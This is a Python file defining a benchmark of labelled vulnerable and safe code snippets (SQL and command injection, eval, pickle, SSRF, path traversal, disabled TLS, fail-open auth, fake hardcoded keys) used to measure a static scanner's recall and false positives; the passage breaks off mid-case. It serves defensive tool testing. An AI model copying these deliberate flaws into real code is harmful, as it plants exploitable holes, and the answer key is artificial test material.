"""準確度題庫:已知答案的小程式。

每一題是一個檔案。有問題的題目寫明「哪一行有哪一類問題」;安全的題目是同一件事的正確寫法,不應該被報。
每一類都同時有「有問題」和「安全」的題目,這樣才量得出誤報。

題庫裡故意留著目前抓不到的題目(例如跨函式的資料流)。抓不到就照實算進召回率,不會為了數字好看而刪掉。
要增加題目,在 CASES 加一筆即可;family 用 FAMILIES 裡的名稱。
"""
from __future__ import annotations

# 類型 → (顯示名稱, 屬於這一類的規則代號前綴)。只有這些前綴的問題會被拿來和答案比對。
FAMILIES = {
    "sql": ("SQL 注入", ("TAINT-SQL", "PX-SQL", "B608")),
    "command": ("指令注入", ("TAINT-CMD", "PX-CMD", "B602", "B605", "B604")),
    "path": ("路徑穿越", ("TAINT-PATH",)),
    "code": ("程式碼注入", ("TAINT-EVAL", "PX-EVAL", "JS001", "B307", "B102")),
    "deserialize": ("不安全的反序列化", ("TAINT-DESER", "PX-DESER", "B301", "B506", "NB002")),
    "xss": ("跨站腳本", ("TAINT-XSS", "JS002", "JS003", "TPL001")),
    "ssrf": ("伺服器端請求偽造", ("TAINT-SSRF",)),
    "secret": ("寫死的密碼與金鑰", ("SEC",)),
    "crypto": ("弱加密與關閉憑證驗證", ("PX-CRYPTO", "PX-TLS", "B303", "B324", "B501")),
    "supply": ("供應鏈", ("PKG00",)),
    "config": ("部署設定", ("CFG-", "MAN0", "PLIST0", "SPR0", "HELM0", "ANS0", "NGX0", "CFN0", "CIW0", "BCP0", "OAS0", "TFAZ0", "TFGCP0",
                         "APC0", "DKR0", "CMP0", "K8S0")),
    "database": ("資料庫", ("DB001", "DB006", "DB008")),
    "memory": ("不檢查長度的記憶體操作", ("PX-MEM",)),
    "web": ("關閉網頁保護", ("PX-WEB",)),
    "auth": ("身分檢查與例外處理", ("AUTH", "EXC")),
    "redirect": ("轉址與大量指派", ("TAINT-REDIRECT", "MASS")),
    "upload": ("檔案上傳與正規表示式", ("UPL", "REDOS")),
    "quality": ("執行不到的程式與沒有檢查的測試", ("DEAD002", "TST001", "CPX")),
    # 不是資安問題,是「會出錯的寫法」。規則代號很多種,所以前綴放得比較寬
    "bugs": ("常見的程式錯誤", ("B0", "B9", "F5", "F6", "F7", "F9", "PLE", "PLW", "SIM115", "DTZ", "ASYNC", "RUF006",
                         "E711", "E712", "E721", "LGC", "MYPY-", "RACE")),
}

KEY = "AKIA" + "QWERTYUIOPASDFGH"       # 拆開寫,這個檔案自己被檢測時才不會被當成外洩的金鑰


def _case(name, path, family, line, code, note="", also=(), extra=None):
    """line:有問題的那一行(從 1 起算);0 表示這一題是安全的寫法,不應該有這一類的問題。
    extra:這一題另外需要的檔案 {路徑: 內容}(第 29 代:跨檔案的題目);只批改 path 這個檔案。"""
    return {"name": name, "path": path, "family": family, "line": line, "code": code, "note": note,
            "also": tuple(also), "extra": dict(extra or {})}   # also:同一題裡其他也算正確的行(例如資料最後被用掉的地方)


CASES = [
    # ---------- SQL 注入 ----------
    _case("Python:外部輸入用 % 組進 SQL", "py/sql_percent.py", "sql", 6,
          "from flask import request\n\n\ndef orders(conn):\n    status = request.args.get('status')\n"
          "    return conn.execute(\"SELECT * FROM orders WHERE status = '%s'\" % status)\n"),
    _case("Python:外部輸入用 f-string 組進 SQL", "py/sql_fstring.py", "sql", 6,
          "from flask import request\n\n\ndef users(conn):\n    name = request.args.get('name')\n"
          "    return conn.execute(f\"SELECT * FROM users WHERE name = '{name}'\")\n"),
    _case("Python:參數化查詢(安全)", "py/sql_safe.py", "sql", 0,
          "from flask import request\n\n\ndef orders(conn):\n    status = request.args.get('status')\n"
          "    return conn.execute('SELECT * FROM orders WHERE status = ?', (status,))\n"),
    _case("Python:先轉成整數才組進 SQL(安全)", "py/sql_int.py", "sql", 0,
          "from flask import request\n\n\ndef user(conn):\n    user_id = int(request.args.get('id'))\n"
          "    return conn.execute('SELECT * FROM users WHERE id = %d' % user_id)\n",
          "轉成整數之後不可能夾帶 SQL"),
    _case("Python:外部輸入經過另一個函式才組進 SQL", "py/sql_cross.py", "sql", 5,
          "from flask import request\n\n\ndef build(status):\n"
          "    return \"SELECT * FROM orders WHERE status = '%s'\" % status\n\n\n"
          "def orders(conn):\n    return conn.execute(build(request.args.get('status')))\n",
          "組字串的地方與執行的地方在不同函式,兩邊都算對", also=(9,)),
    _case("Java:字串相加組出 SQL", "java/Dao.java", "sql", 4,
          "public class Dao {\n    java.sql.Statement st;\n    java.sql.ResultSet find(String name) throws Exception {\n"
          "        return st.executeQuery(\"SELECT * FROM users WHERE name = '\" + name + \"'\");\n    }\n}\n"),
    _case("Java:PreparedStatement(安全)", "java/SafeDao.java", "sql", 0,
          "public class SafeDao {\n    java.sql.Connection c;\n    java.sql.ResultSet find(String name) throws Exception {\n"
          "        java.sql.PreparedStatement ps = c.prepareStatement(\"SELECT * FROM users WHERE name = ?\");\n"
          "        ps.setString(1, name);\n        return ps.executeQuery();\n    }\n}\n"),
    _case("JavaScript:樣板字串組出 SQL", "js/query.js", "sql", 2,
          "function find(db, name) {\n  return db.query(`SELECT * FROM users WHERE name = '${name}'`);\n}\n"),
    _case("JavaScript:用參數陣列(安全)", "js/query_safe.js", "sql", 0,
          "function find(db, name) {\n  return db.query('SELECT * FROM users WHERE name = $1', [name]);\n}\n"),
    _case("PHP:變數直接放進 SQL 字串", "php/find.php", "sql", 3,
          "<?php\nfunction find($db, $name) {\n    return $db->query(\"SELECT * FROM users WHERE name = '$name'\");\n}\n"),
    _case("C#:字串相加組出 SQL", "cs/Repo.cs", "sql", 3,
          "class Repo {\n    System.Data.IDbCommand Make(System.Data.IDbConnection c, string name) {\n"
          "        var sql = \"SELECT * FROM Users WHERE Name = '\" + name + \"'\";\n"
          "        var cmd = c.CreateCommand(); cmd.CommandText = sql; return cmd;\n    }\n}\n"),
    _case("Go:Sprintf 組出 SQL", "go/repo.go", "sql", 6,
          "package repo\n\nimport \"fmt\"\n\nfunc Query(name string) string {\n"
          "\treturn fmt.Sprintf(\"SELECT * FROM users WHERE name = '%s'\", name)\n}\n"),

    # ---------- 指令注入 ----------
    _case("Python:外部輸入組進 shell 指令", "py/cmd_shell.py", "command", 7,
          "import subprocess\n\nfrom flask import request\n\n\ndef ping():\n"
          "    return subprocess.check_output('ping -c 1 ' + request.args.get('host'), shell=True)\n"),
    _case("Python:用參數陣列、不經過 shell(安全)", "py/cmd_safe.py", "command", 0,
          "import subprocess\n\n\ndef ping():\n    return subprocess.check_output(['ping', '-c', '1', 'example.com'])\n"),
    _case("PHP:變數放進 system()", "php/run.php", "command", 3,
          "<?php\nfunction run($host) {\n    return system(\"ping -c 1 \" . $host);\n}\n"),
    _case("Ruby:字串插值放進 system", "rb/run.rb", "command", 2,
          "def run(host)\n  system(\"ping -c 1 #{host}\")\nend\n"),
    _case("JavaScript:樣板字串放進 exec", "js/run.js", "command", 3,
          "const { exec } = require('child_process');\nfunction run(host, cb) {\n  exec(`ping -c 1 ${host}`, cb);\n}\n"),

    # ---------- 路徑穿越 ----------
    _case("Python:外部輸入直接當成檔案路徑", "py/path_open.py", "path", 8,
          "import os\n\nfrom flask import request\n\n\ndef download():\n"
          "    name = request.args.get('name')\n    return open(os.path.join('/var/files', name)).read()\n"),
    _case("Python:固定的檔案路徑(安全)", "py/path_safe.py", "path", 0,
          "def readme():\n    with open('README.md', encoding='utf-8') as handle:\n        return handle.read()\n"),

    # ---------- 程式碼注入 ----------
    _case("Python:外部輸入交給 eval", "py/eval_input.py", "code", 5,
          "from flask import request\n\n\ndef calc():\n    return str(eval(request.args.get('expr')))\n"),
    _case("Python:用 ast.literal_eval 解析資料(安全)", "py/eval_safe.py", "code", 0,
          "import ast\n\n\ndef parse(text):\n    return ast.literal_eval(text)\n"),
    _case("JavaScript:eval", "js/calc.js", "code", 2, "function calc(expr) {\n  return eval(expr);\n}\n"),
    _case("JavaScript:JSON.parse(安全)", "js/parse.js", "code", 0, "function parse(text) {\n  return JSON.parse(text);\n}\n"),
    _case("PHP:include 外部決定的檔案", "php/page.php", "code", 2, "<?php\ninclude($_GET['page']);\n"),

    # ---------- 反序列化 ----------
    _case("Python:外部資料交給 pickle.loads", "py/deser.py", "deserialize", 7,
          "import pickle\n\nfrom flask import request\n\n\ndef load():\n    return pickle.loads(request.get_data())\n"),
    _case("Python:用 json.loads(安全)", "py/deser_safe.py", "deserialize", 0,
          "import json\n\n\ndef load(raw):\n    return json.loads(raw)\n"),
    _case("Java:ObjectInputStream", "java/Load.java", "deserialize", 3,
          "public class Load {\n    Object read(java.io.InputStream in) throws Exception {\n"
          "        return new java.io.ObjectInputStream(in).readObject();\n    }\n}\n"),
    _case("Ruby:Marshal.load", "rb/load.rb", "deserialize", 2, "def load(raw)\n  Marshal.load(raw)\nend\n"),

    # ---------- XSS ----------
    _case("Python:外部輸入直接組進 HTML 樣板", "py/xss.py", "xss", 6,
          "from flask import render_template_string, request\n\n\ndef hello():\n"
          "    name = request.args.get('name')\n    return render_template_string('<h1>Hello ' + name + '</h1>')\n"),
    _case("JavaScript:把變數寫進 innerHTML", "js/render.js", "xss", 2,
          "function show(el, text) {\n  el.innerHTML = '<b>' + text + '</b>';\n}\n"),
    _case("JavaScript:用 textContent(安全)", "js/render_safe.js", "xss", 0,
          "function show(el, text) {\n  el.textContent = text;\n}\n"),

    # ---------- SSRF ----------
    _case("Python:外部輸入當成要連線的網址", "py/ssrf.py", "ssrf", 7,
          "from urllib.request import urlopen\n\nfrom flask import request\n\n\ndef fetch():\n"
          "    return urlopen(request.args.get('url')).read()\n"),
    _case("Python:固定的網址(安全)", "py/ssrf_safe.py", "ssrf", 0,
          "from urllib.request import urlopen\n\n\ndef fetch():\n    return urlopen('https://example.com/status').read()\n"),

    # ---------- 密碼與金鑰 ----------
    _case("AWS 金鑰寫在程式裡", "py/keys.py", "secret", 1, f"AWS_ACCESS_KEY_ID = '{KEY}'\n"),
    _case("密碼寫死在程式裡", "py/login.py", "secret", 1, "DB_PASSWORD = 'Sup3r-S3cret-Pw!'\n"),  # argus: ignore[SEC001] 題庫故意放的假密碼
    _case("私密金鑰貼在檔案裡", "py/pem.py", "secret", 1,
          "KEY = '''-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAxyz\n-----END RSA PRIVATE KEY-----'''\n"),  # argus: ignore[SEC003] 題庫故意放的假金鑰(量 Argus 抓不抓得到)
    _case("連線字串裡有密碼", "py/dsn.py", "secret", 1, "DSN = 'postgres://app:Pa55w0rd-x9@db.internal:5432/shop'\n"),  # argus: ignore[SEC005] 題庫故意放的假連線字串
    _case("從環境變數讀取(安全)", "py/env_ok.py", "secret", 0,
          "import os\n\nDB_PASSWORD = os.environ['DB_PASSWORD']\nAWS_ACCESS_KEY_ID = os.environ.get('AWS_ACCESS_KEY_ID')\n"),
    _case("範例用的假密碼(安全)", "py/placeholder.py", "secret", 0,
          "PASSWORD_HINT = 'changeme'\nEXAMPLE = 'your-password-here'\n", "佔位用的字串不是真的密碼"),

    # ---------- 弱加密 ----------
    _case("Java:用 MD5 雜湊", "java/Hash.java", "crypto", 3,
          "public class Hash {\n    byte[] sum(byte[] data) throws Exception {\n"
          "        return java.security.MessageDigest.getInstance(\"MD5\").digest(data);\n    }\n}\n"),
    _case("Java:用 SHA-256(安全)", "java/GoodHash.java", "crypto", 0,
          "public class GoodHash {\n    byte[] sum(byte[] data) throws Exception {\n"
          "        return java.security.MessageDigest.getInstance(\"SHA-256\").digest(data);\n    }\n}\n"),
    _case("Go:關閉憑證驗證", "go/client.go", "crypto", 6,
          "package client\n\nimport \"crypto/tls\"\n\nfunc Config() *tls.Config {\n"
          "\treturn &tls.Config{InsecureSkipVerify: true}\n}\n"),
    _case("JavaScript:關閉憑證驗證", "js/agent.js", "crypto", 2,
          "const https = require('https');\nconst agent = new https.Agent({ rejectUnauthorized: false });\nmodule.exports = agent;\n"),

    # ---------- 部署設定 ----------
    _case("Dockerfile:用 root 執行", "deploy/root/Dockerfile", "config", 2,
          "FROM python:3.12-slim\nUSER root\nCMD [\"python\", \"app.py\"]\n"),
    _case("Dockerfile:指定一般使用者(安全)", "deploy/ok/Dockerfile", "config", 0,
          "FROM python:3.12-slim@sha256:0000000000000000000000000000000000000000000000000000000000000000\n"
          "RUN useradd app\nUSER app\nHEALTHCHECK CMD [\"python\", \"-c\", \"print(1)\"]\nCMD [\"python\", \"app.py\"]\n"),
    _case("docker-compose:特權模式", "deploy/compose/docker-compose.yml", "config", 4,
          "services:\n  web:\n    image: shop:1.0\n    privileged: true\n"),
    _case("Kubernetes:特權容器", "deploy/k8s/pod.yaml", "config", 14,
          "apiVersion: v1\nkind: Pod\nmetadata:\n  name: web\nspec:\n  containers:\n    - name: web\n"
          "      image: shop:1.0\n      resources:\n        limits:\n          memory: 256Mi\n          cpu: 500m\n"
          "      securityContext:\n        privileged: true\n"),

    # ---------- 資料庫 ----------
    _case("SQL 檔:資料表沒有主鍵", "db/no_pk.sql", "database", 1,
          "CREATE TABLE audit_log (\n    message TEXT,\n    created_at TEXT\n);\n"),
    _case("SQL 檔:有主鍵(安全)", "db/with_pk.sql", "database", 0,
          "CREATE TABLE customers (\n    id INTEGER PRIMARY KEY,\n    name TEXT NOT NULL\n);\n"),
    _case("沒有 WHERE 的 DELETE", "db/purge.sql", "database", 1, "DELETE FROM sessions;\n"),
    _case("有 WHERE 的 DELETE(安全)", "db/purge_ok.sql", "database", 0,
          "DELETE FROM sessions WHERE expires_at < CURRENT_TIMESTAMP;\n"),

    # ---------- 記憶體 ----------
    _case("C:gets 不檢查長度", "c/read.c", "memory", 5,
          "#include <stdio.h>\n\nvoid read_name(void) {\n    char name[16];\n    gets(name);\n}\n"),
    _case("C:fgets 有長度限制(安全)", "c/read_ok.c", "memory", 0,
          "#include <stdio.h>\n\nvoid read_name(void) {\n    char name[16];\n    fgets(name, sizeof name, stdin);\n}\n"),
    # ---- 經過另一個函式、物件屬性的資料流(第三輪挑戰之後補上的分析)----
    _case("Python:外部輸入經過另一個函式才當成檔案路徑", "py/path_cross.py", "path", 5,
          "from flask import request\n\n\ndef read(name):\n    return open('/var/files/' + name).read()\n\n\n"
          "def download():\n    return read(request.args.get('name'))\n",
          "外部輸入經過同一個檔案的另一個函式", also=(9,)),
    _case("Python:外部輸入先存進物件屬性,之後才當成網址", "py/ssrf_attr.py", "ssrf", 12,
          "from urllib.request import urlopen\n\nfrom flask import request\n\n\nclass Job:\n"
          "    def __init__(self):\n        self.url = request.args.get('url')\n\n"
          "    def run(self):\n        # 資料是從 self.url 來的\n        return urlopen(self.url).read()\n",
          "外部輸入先存在 self 的屬性上"),
    _case("Python:從資料庫讀出來的值再組進 SQL(二次注入)", "py/sql_second.py", "sql", 3,
          "def rename(conn):\n    name = conn.execute('SELECT name FROM users WHERE id = 1').fetchone()[0]\n"
          "    conn.execute(\"UPDATE users SET nick = '\" + name + \"' WHERE id = 1\")\n",
          "資料庫裡的值也可能是使用者之前存進去的"),

    _case("Python:危險操作在另一個檔案的函式裡(被呼叫的那一邊)", "py/xfile_reports.py", "sql", 0,
          "def run_status_report(conn, status):\n    return conn.execute('SELECT * FROM orders WHERE status = ?', (status,))\n\n\n"
          "def read_export(name):\n    return open('/var/exports/' + name).read()\n",
          "這個檔案自己沒有外部輸入;問題成立在呼叫它的地方"),
    _case("Python:外部輸入傳給另一個檔案的函式,在那裡當成檔案路徑", "py/xfile_api.py", "path", 7,
          "from flask import request\n\nfrom py.xfile_reports import read_export\n\n\ndef download():\n"
          "    return read_export(request.args.get('name'))\n",
          "跨檔案的資料流"),

    # ---- 目前的分析追不到的寫法(留著,照實算進召回率)----
    _case("Python:外部輸入經過建構子存進物件,之後才當成網址", "py/ssrf_ctor.py", "ssrf", 11,
          "from urllib.request import urlopen\n\nfrom flask import request\n\n\nclass Job:\n"
          "    def __init__(self, url):\n        self.url = url\n\n"
          "    def run(self):\n        return urlopen(self.url).read()\n\n\n"
          "def start():\n    return Job(request.args.get('url')).run()\n",
          "外部輸入從建構子的參數進來,存在物件上", also=(15,)),
    _case("Python:用字典查出要呼叫的函式,再把外部輸入傳進去", "py/path_dispatch.py", "path", 5,
          "from flask import request\n\n\ndef read_file(name):\n    return open('/var/files/' + name).read()\n\n\n"
          "ACTIONS = {'read': read_file}\n\n\n"
          "def handle():\n    return ACTIONS[request.args.get('action')](request.args.get('name'))\n",
          "字典裡的每個函式都當成可能被呼叫", also=(12,)),
    _case("Python:外部輸入先放進模組層的變數,別的函式再拿來用", "py/ssrf_global.py", "ssrf", 13,
          "from urllib.request import urlopen\n\nfrom flask import request\n\nLAST = {}\n\n\n"
          "def remember():\n    LAST['url'] = request.args.get('url')\n\n\n"
          "def fetch():\n    return urlopen(LAST['url']).read()\n",
          "外部輸入先放進模組層的變數"),

    _case("Python:外部輸入放進佇列,另一個函式取出來才當成檔案路徑", "py/path_queue.py", "path", 14,
          "import queue\n\nfrom flask import request\n\nJOBS = queue.Queue()\n\n\n"
          "def submit():\n    JOBS.put(request.args.get('name'))\n\n\n"
          "def work():\n    name = JOBS.get()\n    return open('/var/files/' + name).read()\n",
          "模組層的佇列被放進外部輸入之後,從裡面拿出來的也算外部輸入"),
    _case("Python:用 getattr 依外部輸入挑方法來呼叫", "py/path_getattr.py", "path", 6,
          "from flask import request\n\n\nclass Files:\n    def read(self, name):\n"
          "        return open('/var/files/' + name).read()\n\n\n"
          "def handle():\n    return getattr(Files(), request.args.get('action'))(request.args.get('name'))\n",
          "類別的每個方法都當成可能被呼叫", also=(10,)),

    # ---------- 常見的程式錯誤(第三組挑戰者要求加入:這些不是漏洞,但會讓程式出錯)----------
    _case("可變的預設參數:每次呼叫共用同一個清單", "py/bug_default.py", "bugs", 1,
          "def add(item, bucket=[]):\n    bucket.append(item)\n    return bucket\n"),
    _case("預設參數用 None(安全)", "py/bug_default_ok.py", "bugs", 0,
          "def add(item, bucket=None):\n    bucket = [] if bucket is None else bucket\n    bucket.append(item)\n    return bucket\n"),
    _case("檔案開了沒有關", "py/bug_open.py", "bugs", 2,
          "def first_line(path):\n    handle = open(path, encoding='utf-8')\n    return handle.readline()\n"),
    _case("用 with 開檔(安全)", "py/bug_open_ok.py", "bugs", 0,
          "def first_line(path):\n    with open(path, encoding='utf-8') as handle:\n        return handle.readline()\n"),
    _case("finally 裡 return,例外被吃掉", "py/bug_finally.py", "bugs", 5,
          "def load(path):\n    try:\n        return open(path).read()\n    finally:\n        return ''\n", also=(3,)),
    _case("沒有時區的現在時間", "py/bug_naive_time.py", "bugs", 5,
          "from datetime import datetime\n\n\ndef stamp():\n    return datetime.utcnow().isoformat()\n"),
    _case("有時區的現在時間(安全)", "py/bug_time_ok.py", "bugs", 0,
          "from datetime import datetime, timezone\n\n\ndef stamp():\n    return datetime.now(timezone.utc).isoformat()\n"),
    _case("async 函式裡用 time.sleep,整個事件迴圈被卡住", "py/bug_async_sleep.py", "bugs", 5,
          "import time\n\n\nasync def wait():\n    time.sleep(1)\n    return True\n"),
    _case("建立背景工作卻沒有留著它,可能做到一半就被回收", "py/bug_task.py", "bugs", 5,
          "import asyncio\n\n\nasync def start(job):\n    asyncio.create_task(job())\n"),
    _case("和 None 比較用 ==", "py/bug_none.py", "bugs", 2,
          "def missing(value):\n    return value == None\n"),
    _case("和 None 比較用 is(安全)", "py/bug_none_ok.py", "bugs", 0,
          "def missing(value):\n    return value is None\n"),
    _case("沒有作用的比較:寫了 == 但沒有用它的結果", "py/bug_useless.py", "bugs", 2,
          "def check(total):\n    total == 0\n    return total\n"),
    _case("迴圈變數被內層迴圈蓋掉", "py/bug_shadow_loop.py", "bugs", 3,
          "def pairs(rows):\n    for row in rows:\n        for row in row:\n            print(row)\n"),
    _case("索引多一格:range(len(x) + 1) 會超出範圍", "py/bug_index.py", "bugs", 3,
          "def total(prices):\n    result = 0\n    for i in range(len(prices) + 1):\n        result += prices[i]\n    return result\n",
          "迴圈會跑到 len(prices),那一格不存在", also=(4,)),
    _case("正常的索引迴圈(安全)", "py/bug_index_ok.py", "bugs", 0,
          "def total(prices):\n    result = 0\n    for i in range(len(prices)):\n        result += prices[i]\n    return result\n"),
    _case("比較兩個型別用 ==,子類別會判斷錯", "py/bug_type.py", "bugs", 2,
          "def is_text(value):\n    return type(value) == str\n"),
    _case("除以長度之前沒有檢查是不是空的", "py/bug_empty_div.py", "bugs", 2,
          "def average(values):\n    return sum(values) / len(values)\n",
          "空清單會除以零"),
    _case("條件永遠不成立:同一個變數同時大於 10 又小於 5", "py/bug_impossible.py", "bugs", 2,
          "def in_range(n):\n    if n > 10 and n < 5:\n        return True\n    return False\n",
          "兩個條件互相矛盾"),

    _case("有檢查是不是空的才除(安全)", "py/bug_empty_div_ok.py", "bugs", 0,
          "def average(values):\n    if not values:\n        return 0\n    return sum(values) / len(values)\n"),
    _case("合理的範圍條件(安全)", "py/bug_range_ok.py", "bugs", 0,
          "def in_range(n):\n    if n > 5 and n < 10:\n        return True\n    return False\n"),
    _case("呼叫 async 函式忘了 await,拿到的不是結果", "py/bug_await.py", "bugs", 9,
          "async def fetch_price(item):\n    return 10\n\n\nasync def total(items):\n    result = 0\n"
          "    for item in items:\n        price = fetch_price(item)\n        result = result + price\n    return result\n",
          "同一個檔案裡的 async 函式,結果沒有 await 就拿去計算", also=(8,)),
    _case("邊走訪邊刪除同一個清單,會漏掉元素", "py/bug_mutate.py", "bugs", 4,
          "def drop_empty(rows):\n    for row in rows:\n        if not row:\n            rows.remove(row)\n    return rows\n",
          "迴圈走訪的和被修改的是同一個名稱"),
    _case("金額用浮點數比較相等", "py/bug_float.py", "bugs", 2,
          "def paid_in_full(paid, due):\n    return paid * 1.1 == due * 1.1\n",
          "帶小數的計算結果用 == 比較"),

    _case("有 await 的 async 呼叫(安全)", "py/bug_await_ok.py", "bugs", 0,
          "import asyncio\n\n\nasync def fetch_price(item):\n    return 10\n\n\nasync def total(items):\n"
          "    first = await fetch_price(items[0])\n    task = asyncio.create_task(fetch_price(items[1]))\n"
          "    pending = fetch_price(items[2])\n    return first + await task + await pending\n"),
    _case("走訪複本再刪除(安全)", "py/bug_mutate_ok.py", "bugs", 0,
          "def drop_empty(rows):\n    for row in list(rows):\n        if not row:\n            rows.remove(row)\n    return rows\n"),
    _case("找到就刪掉並離開迴圈(安全)", "py/bug_mutate_break.py", "bugs", 0,
          "def drop_first(rows, key):\n    for row in rows:\n        if row == key:\n            rows.remove(row)\n            break\n    return rows\n"),
    _case("金額用整數比較(安全)", "py/bug_float_ok.py", "bugs", 0,
          "def paid_in_full(paid_cents, due_cents):\n    return paid_cents * 2 == due_cents * 2\n"),
    _case("字典裡的函式只收到固定的值(安全)", "py/path_dispatch_ok.py", "path", 0,
          "from flask import request\n\n\ndef read_file(name):\n    return open('/var/files/' + name).read()\n\n\n"
          "ACTIONS = {'read': read_file}\n\n\n"
          "def handle():\n    return ACTIONS[request.args.get('action')]('readme.txt')\n"),
    _case("佇列裡放的是固定的值(安全)", "py/path_queue_ok.py", "path", 0,
          "import queue\n\nJOBS = queue.Queue()\n\n\n"
          "def submit():\n    JOBS.put('daily.csv')\n\n\n"
          "def work():\n    name = JOBS.get()\n    return open('/var/files/' + name).read()\n"),
    # ---------- 這套工具做不到的:留在題庫裡,召回率才不會被自己出的題目灌水 ----------
    _case("折扣被套用兩次:程式沒有任何語法或資料流上的異常", "py/biz_discount.py", "bugs", 3,
          "def final_price(price, rate):\n    discounted = price * (1 - rate)\n    return discounted * (1 - rate)\n",
          "業務邏輯錯誤:要知道折扣只該算一次才看得出來。只有知道需求的人(或讀得懂需求的 AI)抓得到"),
    _case("先檢查餘額、再扣款,中間沒有鎖:兩個請求同時進來會扣成負的", "py/biz_race.py", "bugs", 3,
          "def withdraw(account, amount):\n    if account.balance >= amount:\n        account.balance = account.balance - amount\n"
          "        account.save()\n    return account.balance\n",
          "先檢查一個欄位、再用它現在的值算新值存回去,函式裡沒有鎖(推測)"),

    # ---------- 第四批:CWE Top 25(2025)與 OWASP 2025 新列出的幾類 ----------
    _case("在交易裡鎖住再扣款(安全)", "py/biz_race_ok.py", "bugs", 0,
          "def withdraw(session, account, amount):\n    with session.begin():\n        row = session.query(Account).with_for_update().get(account.id)\n"
          "        if row.balance >= amount:\n            row.balance = row.balance - amount\n            session.commit()\n    return row.balance\n"),
    _case("會改資料的路由沒有身分檢查,別的路由有", "py/auth_missing.py", "auth", 13,
          "from flask import Flask, request\nfrom flask_login import login_required\n\napp = Flask(__name__)\n\n\n"
          "@app.route('/orders', methods=['POST'])\n@login_required\ndef create_order():\n    return save(request.json)\n\n\n"
          "@app.route('/orders/<int:order_id>', methods=['DELETE'])\ndef delete_order(order_id):\n    return remove(order_id)\n",
          "用專案裡別的路由當基準", also=(14,)),
    _case("每個會改資料的路由都有身分檢查(安全)", "py/auth_ok.py", "auth", 0,
          "from flask import Flask, request\nfrom flask_login import login_required\n\napp2 = Flask(__name__)\n\n\n"
          "@app2.route('/items', methods=['POST'])\n@login_required\ndef create_item():\n    return save(request.json)\n\n\n"
          "@app2.route('/items/<int:item_id>', methods=['DELETE'])\n@login_required\ndef delete_item(item_id):\n    return remove(item_id, owner=current_user.id)\n\n\n"
          "@app2.route('/login', methods=['POST'])\ndef login():\n    return start_session(request.json)\n"),
    _case("檢查權限的函式在出錯時回傳 True", "py/exc_failopen.py", "auth", 4,
          "def is_allowed(user, resource):\n    try:\n        return lookup(user, resource)\n    except Exception:\n        return True\n",
          "出錯時放行", also=(5,)),
    _case("檢查權限的函式在出錯時拒絕(安全)", "py/exc_failclosed.py", "auth", 0,
          "def is_permitted(user, resource):\n    try:\n        return lookup(user, resource)\n    except Exception:\n        return False\n"),
    _case("路由把例外的內容回給使用者", "py/exc_leak.py", "auth", 11,
          "from flask import Flask, jsonify\n\napp3 = Flask(__name__)\n\n\n@app3.route('/report')\ndef report():\n    try:\n"
          "        return jsonify(build())\n    except Exception as e:\n        return jsonify({'error': str(e)}), 500\n"),
    _case("路由只回固定的錯誤訊息(安全)", "py/exc_leak_ok.py", "auth", 0,
          "import logging\n\nfrom flask import Flask, jsonify\n\napp4 = Flask(__name__)\n\n\n@app4.route('/report2')\ndef report2():\n    try:\n"
          "        return jsonify(build())\n    except Exception as e:\n        logging.exception('report failed: %s', e)\n"
          "        return jsonify({'error': 'internal error'}), 500\n"),
    _case("上傳的檔案用使用者給的檔名直接存", "py/upload.py", "upload", 10,
          "import os\n\nfrom flask import Flask, request\n\napp5 = Flask(__name__)\n\n\n@app5.route('/upload', methods=['POST'])\ndef upload():\n"
          "    f = request.files['file']\n    f.save(os.path.join('/srv/uploads', f.filename))\n    return 'ok'\n", "", also=(11,)),
    _case("上傳的檔名先經過 secure_filename(安全)", "py/upload_ok.py", "upload", 0,
          "import os\n\nfrom flask import Flask, request\nfrom werkzeug.utils import secure_filename\n\napp6 = Flask(__name__)\n\n\n"
          "@app6.route('/upload2', methods=['POST'])\ndef upload2():\n    f = request.files['file']\n"
          "    f.save(os.path.join('/srv/uploads', secure_filename(f.filename)))\n    return 'ok'\n"),
    _case("巢狀重複的正規表示式,遇到特定輸入會卡死", "py/redos.py", "upload", 5,
          "import re\n\n\ndef valid(text):\n    return re.match(r'^(\\w+\\s?)+$', text) is not None\n"),
    _case("沒有巢狀重複的正規表示式(安全)", "py/redos_ok.py", "upload", 0,
          "import re\n\n\ndef valid_code(text):\n    return re.match(r'^(\\d{3})-(\\d+)$', text) is not None\n"),
    _case("return 後面還有程式,永遠執行不到", "py/dead_after_return.py", "quality", 3,
          "def close(order):\n    return order.total\n    order.status = 'closed'\n    order.save()\n", "", also=(4,)),
    _case("提早 return 之後的程式在另一個分支(安全)", "py/dead_ok.py", "quality", 0,
          "def close2(order):\n    if order.closed:\n        return order.total\n    order.status = 'closed'\n    return order.total\n"),
    _case("測試沒有任何檢查", "tests/test_nothing.py", "quality", 1,
          "def test_total_runs():\n    total = sum([1, 2, 3])\n    print(total)\n"),
    _case("測試有檢查(安全)", "tests/test_something.py", "quality", 0,
          "def test_total_is_six():\n    assert sum([1, 2, 3]) == 6\n"),
    # 做不到的:留著
    _case("使用者可以用別人的訂單編號看到別人的訂單", "py/biz_idor.py", "auth", 9,
          "from flask import Flask, jsonify\nfrom flask_login import login_required\n\napp7 = Flask(__name__)\n\n\n"
          "@app7.route('/orders/<int:order_id>')\n@login_required\ndef show_order(order_id):\n    return jsonify(load_order(order_id))\n",
          "有登入檢查,但函式裡沒有提到目前的使用者或擁有者(推測)", also=(10,)),

    # ---------- 第五批 ----------
    _case("取訂單時有確認擁有者(安全)", "py/biz_idor_ok.py", "auth", 0,
          "from flask import Flask, abort, jsonify\nfrom flask_login import current_user, login_required\n\napp8 = Flask(__name__)\n\n\n"
          "@app8.route('/orders2/<int:order_id>')\n@login_required\ndef show_order2(order_id):\n    order = load_order(order_id)\n"
          "    if order.owner_id != current_user.id:\n        abort(403)\n    return jsonify(order)\n"),
    _case("把外部輸入直接當成轉址的目的地", "py/redirect.py", "redirect", 8,
          "from flask import Flask, redirect, request\n\napp9 = Flask(__name__)\n\n\n@app9.route('/go')\ndef go():\n"
          "    return redirect(request.args.get('next'))\n"),
    _case("轉址到固定的站內路徑(安全)", "py/redirect_ok.py", "redirect", 0,
          "from flask import Flask, redirect\n\napp10 = Flask(__name__)\n\n\n@app10.route('/done')\ndef done():\n    return redirect('/home')\n"),
    _case("把整包請求資料展開成模型的欄位", "py/mass.py", "redirect", 8,
          "from flask import Flask, request\n\napp11 = Flask(__name__)\n\n\n@app11.route('/users', methods=['POST'])\ndef create_user():\n"
          "    user = User(**request.json)\n    return save(user)\n"),
    _case("只取允許的欄位(安全)", "py/mass_ok.py", "redirect", 0,
